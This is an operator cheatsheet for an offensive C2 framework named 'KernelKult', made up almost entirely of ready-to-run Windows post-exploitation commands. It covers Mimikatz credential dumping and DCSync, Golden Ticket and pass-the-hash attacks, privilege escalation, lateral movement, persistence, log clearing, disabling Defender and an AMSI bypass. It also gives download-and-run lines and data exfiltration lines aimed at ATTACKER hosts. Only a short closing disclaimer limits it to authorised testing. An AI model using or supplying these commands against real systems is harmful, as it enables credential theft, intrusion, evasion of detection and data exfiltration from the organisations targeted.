# KernelKult — Command Reference & Cheatsheet
> **Operator Field Manual** — Complete reference for post-exploitation, privilege escalation, lateral movement, and persistence.

---

## 🔑 Mimikatz Commands

### Privilege & Token
```
privilege::debug                          # Enable debug privilege (WAJIB sebelum dump)
token::elevate                            # Elevate to SYSTEM token
token::elevate /domainadmin               # Impersonate domain admin token
token::whoami                             # Siapa token aktif saat ini
token::list                               # List semua token available
token::revert                             # Kembali ke token asli
```

### Credential Dumping
```
sekurlsa::logonpasswords                  # Dump semua credential dari LSASS (plaintext/hash)
sekurlsa::wdigest                         # Dump WDigest passwords (plaintext jika enabled)
sekurlsa::kerberos                        # Dump Kerberos tickets dari memori
sekurlsa::msv                             # Dump NTLM hashes dari MSV provider
sekurlsa::tspkg                           # Dump TsPkg credentials (RDP)
sekurlsa::livessp                         # Dump LiveSSP credentials
sekurlsa::ssp                             # Dump SSP credentials
sekurlsa::credman                         # Dump Credential Manager entries
sekurlsa::dpapi                           # Dump DPAPI masterkeys
sekurlsa::minidump lsass.dmp             # Dump dari file minidump (offline)
```

### SAM & NTDS
```
lsadump::sam                              # Dump SAM database (local hashes)
lsadump::sam /system:SYSTEM /sam:SAM      # Offline SAM dump dari file registry
lsadump::secrets                          # Dump LSA secrets
lsadump::cache                            # Dump cached domain credentials (DCC2)
lsadump::dcsync /user:Administrator       # DCSync — dump hash tanpa sentuh DC disk
lsadump::dcsync /user:krbtgt              # DCSync krbtgt untuk Golden Ticket
lsadump::dcsync /all /csv                 # DCSync semua akun, format CSV
lsadump::lsa /patch                       # Patch LSASS untuk dump LSA
lsadump::trust /patch                     # Dump trust keys antar domain
```

### Kerberos Attacks
```
kerberos::list                            # List Kerberos tickets di memori
kerberos::list /export                    # Export semua ticket ke .kirbi files
kerberos::ptt ticket.kirbi                # Pass-The-Ticket — inject ticket ke session
kerberos::purge                           # Purge semua tickets dari cache

# Golden Ticket (Domain Persistence)
kerberos::golden /user:Administrator /domain:corp.local /sid:S-1-5-21-... /krbtgt:<NTLM_HASH> /ptt

# Silver Ticket (Service-level access)
kerberos::golden /user:Administrator /domain:corp.local /sid:S-1-5-21-... /target:dc01.corp.local /service:cifs /rc4:<SERVICE_HASH> /ptt
```

### Pass-The-Hash (PTH)
```
sekurlsa::pth /user:Administrator /domain:corp.local /ntlm:<HASH>
sekurlsa::pth /user:Administrator /domain:corp.local /ntlm:<HASH> /run:cmd.exe
sekurlsa::pth /user:Administrator /domain:. /ntlm:<HASH> /run:powershell.exe
```

### DPAPI (Data Protection API)
```
dpapi::masterkey /in:"C:\Users\...\masterkey" /sid:S-1-5-21-... /password:Password123
dpapi::cred /in:"C:\Users\...\Credentials\..."
vault::cred                               # Dump Windows Vault credentials
vault::list                               # List vault entries
```

### Crypto & Certificates
```
crypto::listkeys                          # List crypto keys
crypto::listcertificates                  # List certificates
crypto::exportcertificates                # Export all certificates
crypto::capi                              # Patch CryptoAPI for key export
crypto::cng                               # Patch CNG for key export
```

### Misc Mimikatz
```
misc::cmd                                 # Spawn CMD as current user
misc::skeleton                            # Skeleton Key attack (backdoor DC)
misc::memssp                              # Inject SSP into LSASS (log plaintext creds)
process::list                             # List running processes
service::list                             # List services
event::clear                              # Clear security event log
```

---

## 🖥️ Windows CMD — Reconnaissance

### System Info
```cmd
systeminfo                                :: OS version, hotfixes, boot time
hostname                                  :: Nama komputer
whoami /all                               :: User, groups, privileges
set                                       :: Environment variables
wmic os get caption,version,buildnumber   :: Versi OS detail
wmic cpu get name                         :: Info CPU
wmic memorychip get capacity              :: Info RAM
```

### Network Recon
```cmd
ipconfig /all                             :: Semua interface & DNS
arp -a                                    :: ARP cache (host discovery)
route print                               :: Routing table
netstat -ano                              :: Port listening & established
nslookup dc01.corp.local                  :: DNS lookup
net view                                  :: List shared resources di network
net view /domain                          :: List semua domain di network
net view \\TARGET                         :: List shares di host tertentu
net share                                 :: List local shares
tracert 10.10.10.1                        :: Trace route ke target
pathping 10.10.10.1                       :: Advanced trace route
nbtstat -A 10.10.10.5                     :: NetBIOS info dari IP
```

### User & Group Enumeration
```cmd
net user                                  :: List local users
net user Administrator                    :: Detail user Administrator
net localgroup                            :: List local groups
net localgroup Administrators             :: Members of Administrators group
net group /domain                         :: List domain groups
net group "Domain Admins" /domain         :: Members of Domain Admins
net group "Enterprise Admins" /domain     :: Members of Enterprise Admins
net user /domain                          :: List semua domain users
net accounts                              :: Password policy
net accounts /domain                      :: Domain password policy
```

### Service & Process
```cmd
tasklist /v                               :: List processes verbose
tasklist /svc                             :: Processes dengan services
sc query                                  :: List semua services
sc query state=all                        :: Semua services (active & inactive)
sc qc "ServiceName"                       :: Detail konfigurasi service
wmic service get name,pathname            :: Service paths (unquoted path check)
wmic process get name,processid,commandline :: Running processes detail
```

---

## ⚡ Privilege Escalation

### Check Privileges
```cmd
whoami /priv                              :: List current privileges
whoami /groups                            :: List group memberships
accesschk.exe -uwcqv "Everyone" *        :: Writable services
icacls "C:\Program Files\*" /T            :: File permission check
```

### Unquoted Service Path
```cmd
:: Cari service dengan path tanpa quotes
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "C:\Windows\\" | findstr /i /v """
```

### Weak Service Permissions
```cmd
sc qc VulnerableService                   :: Cek konfigurasi
sc config VulnerableService binpath= "C:\shell.exe"
sc stop VulnerableService
sc start VulnerableService
```

### Registry Escalation
```cmd
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
:: Jika keduanya = 1, bisa install MSI sebagai SYSTEM
msiexec /quiet /qn /i malicious.msi
```

### Token Manipulation
```cmd
:: Menggunakan Potato exploits
JuicyPotato.exe -l 1234 -p cmd.exe -a "/c net user hacker Pass123! /add" -t *
PrintSpoofer.exe -i -c cmd.exe           :: PrintSpoofer (SeImpersonate)
GodPotato.exe -cmd "cmd /c whoami"       :: GodPotato
```

### Scheduled Tasks
```cmd
schtasks /query /fo LIST /v               :: List scheduled tasks
schtasks /create /tn "Backdoor" /tr "C:\shell.exe" /sc onlogon /ru SYSTEM
schtasks /run /tn "Backdoor"
```

### UAC Bypass
```cmd
:: Fodhelper bypass
reg add HKCU\Software\Classes\ms-settings\Shell\Open\command /d "cmd.exe" /f
reg add HKCU\Software\Classes\ms-settings\Shell\Open\command /v DelegateExecute /t REG_SZ /f
fodhelper.exe

:: EventViewer bypass
reg add HKCU\Software\Classes\mscfile\shell\open\command /d "cmd.exe" /f
eventvwr.exe
```

---

## 🔄 Lateral Movement & Pivoting

### PsExec Style
```cmd
psexec.exe \\TARGET -u DOMAIN\Admin -p Password123 cmd.exe
psexec.exe \\TARGET -s cmd.exe            :: Run as SYSTEM
wmic /node:TARGET /user:Admin /password:Pass123 process call create "cmd.exe /c whoami > C:\output.txt"
```

### WinRM
```cmd
winrs -r:TARGET -u:Admin -p:Pass123 cmd
winrs -r:TARGET -u:DOMAIN\Admin "whoami"
```

### PowerShell Remoting
```powershell
Enter-PSSession -ComputerName TARGET -Credential DOMAIN\Admin
Invoke-Command -ComputerName TARGET -ScriptBlock { whoami } -Credential DOMAIN\Admin
$s = New-PSSession -ComputerName TARGET
Invoke-Command -Session $s -ScriptBlock { whoami }
```

### RDP Hijacking
```cmd
query user                                :: List active RDP sessions
tscon <SESSION_ID> /dest:rdp-tcp#0        :: Hijack session (as SYSTEM)
```

### SMB Relay & Shares
```cmd
net use \\TARGET\C$ /user:DOMAIN\Admin Password123
copy shell.exe \\TARGET\C$\Windows\Temp\
dir \\TARGET\C$\Users\                    :: Browse remote drive
net use * /delete /y                      :: Cleanup connections
```

### SSH Tunneling (Port Forwarding)
```cmd
:: Local port forward
ssh -L 8080:internal-target:80 user@pivot

:: Dynamic SOCKS proxy
ssh -D 9050 user@pivot
:: Gunakan proxychains untuk routing traffic

:: Remote port forward
ssh -R 4444:localhost:4444 user@pivot
```

### Chisel (HTTP Tunneling)
```cmd
:: Server (attacker)
chisel server -p 8080 --reverse

:: Client (victim → pivot)
chisel client ATTACKER:8080 R:9050:socks
```

### Netsh Port Forwarding
```cmd
netsh interface portproxy add v4tov4 listenport=8080 listenaddress=0.0.0.0 connectport=80 connectaddress=10.10.10.5
netsh interface portproxy show all
netsh interface portproxy delete v4tov4 listenport=8080 listenaddress=0.0.0.0
```

---

## 🔒 Persistence

### Registry Run Keys
```cmd
reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v Updater /t REG_SZ /d "C:\agent.exe" /f
reg add HKLM\Software\Microsoft\Windows\CurrentVersion\Run /v Updater /t REG_SZ /d "C:\agent.exe" /f
```

### Startup Folder
```cmd
copy agent.exe "%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\"
```

### Service Creation
```cmd
sc create "WindowsUpdate" binpath= "C:\agent.exe" start= auto
sc description "WindowsUpdate" "Windows Update Service Manager"
sc start "WindowsUpdate"
```

### WMI Event Subscription
```powershell
$filter = Set-WmiInstance -Class __EventFilter -Arguments @{
    Name = 'PersistFilter'; EventNamespace = 'root\cimv2'
    QueryLanguage = 'WQL'; Query = "SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'"
}
$consumer = Set-WmiInstance -Class CommandLineEventConsumer -Arguments @{
    Name = 'PersistConsumer'; CommandLineTemplate = 'C:\agent.exe'
}
Set-WmiInstance -Class __FilterToConsumerBinding -Arguments @{
    Filter = $filter; Consumer = $consumer
}
```

### DLL Hijacking
```cmd
:: Cari DLL yang di-load dari writable path
procmon.exe                               :: Monitor DLL loads, filter NAME NOT FOUND
:: Copy malicious DLL ke path yang dicari
```

---

## 🧹 Anti-Forensics & Cleanup

### Log Clearing
```cmd
wevtutil cl Security                      :: Clear Security log
wevtutil cl System                        :: Clear System log
wevtutil cl Application                   :: Clear Application log
for /F "tokens=*" %1 in ('wevtutil el') do wevtutil cl "%1"  :: Clear ALL logs
```

### Artifact Removal
```cmd
del /f /q %TEMP%\*.exe                    :: Hapus temp executables
del /f /q C:\agent.exe                    :: Hapus payload
attrib +h +s C:\agent.exe                 :: Hidden + System attribute
cipher /w:C:                              :: Wipe free space (anti-recovery)
```

### Timestomping
```powershell
$(Get-Item C:\agent.exe).CreationTime = "01/01/2020 00:00:00"
$(Get-Item C:\agent.exe).LastWriteTime = "01/01/2020 00:00:00"
$(Get-Item C:\agent.exe).LastAccessTime = "01/01/2020 00:00:00"
```

### Disable Defender
```cmd
sc stop WinDefend
sc config WinDefend start= disabled
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender" /v DisableAntiSpyware /t REG_DWORD /d 1 /f
Set-MpPreference -DisableRealtimeMonitoring $true
```

---

## 🛡️ Defense Evasion (CMD/PowerShell)

### AMSI Bypass
```powershell
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
```

### PowerShell Execution Policy Bypass
```powershell
powershell -ep bypass
powershell -exec bypass -nop -w hidden -c "IEX(...)"
Set-ExecutionPolicy Unrestricted -Scope CurrentUser
```

### Constrained Language Mode Bypass
```powershell
$env:__PSLockdownPolicy = 0              :: Jika tidak di-enforce GPO
```

### LOLBins (Living Off the Land)
```cmd
certutil -urlcache -split -f http://ATTACKER/agent.exe C:\agent.exe
bitsadmin /transfer job /download /priority high http://ATTACKER/agent.exe C:\agent.exe
rundll32 javascript:"\..\mshtml,RunHTMLApplication";document.write();h=new%20ActiveXObject("WScript.Shell").Run("cmd /c whoami")
mshta http://ATTACKER/payload.hta
regsvr32 /s /n /u /i:http://ATTACKER/payload.sct scrobj.dll
```

---

## 📡 File Transfer

### Upload ke Target
```cmd
certutil -urlcache -split -f http://ATTACKER:8000/file.exe C:\file.exe
powershell -c "(New-Object Net.WebClient).DownloadFile('http://ATTACKER:8000/file.exe','C:\file.exe')"
powershell -c "Invoke-WebRequest http://ATTACKER:8000/file.exe -OutFile C:\file.exe"
bitsadmin /transfer job http://ATTACKER:8000/file.exe C:\file.exe
curl http://ATTACKER:8000/file.exe -o C:\file.exe
```

### Exfiltration dari Target
```cmd
:: Via SMB
copy C:\loot.zip \\ATTACKER\share\

:: Via HTTP (PowerShell)
powershell -c "$b=[IO.File]::ReadAllBytes('C:\loot.zip');Invoke-RestMethod -Uri http://ATTACKER:8000/upload -Method POST -Body $b"

:: Via DNS (slow but stealthy)
for /F %i in (data.txt) do nslookup %i.exfil.attacker.com
```

---

## ⚙️ C2 Maintenance

### Reset Database
```bash
# Hapus database untuk membersihkan kaitan agents lama
rm c2/kernelkult.db
```

> **⚠️ DISCLAIMER**: Dokumen ini hanya untuk keperluan edukasi, riset keamanan, dan pengujian penetrasi yang sah dengan izin tertulis. Penggunaan tanpa otorisasi adalah ilegal.
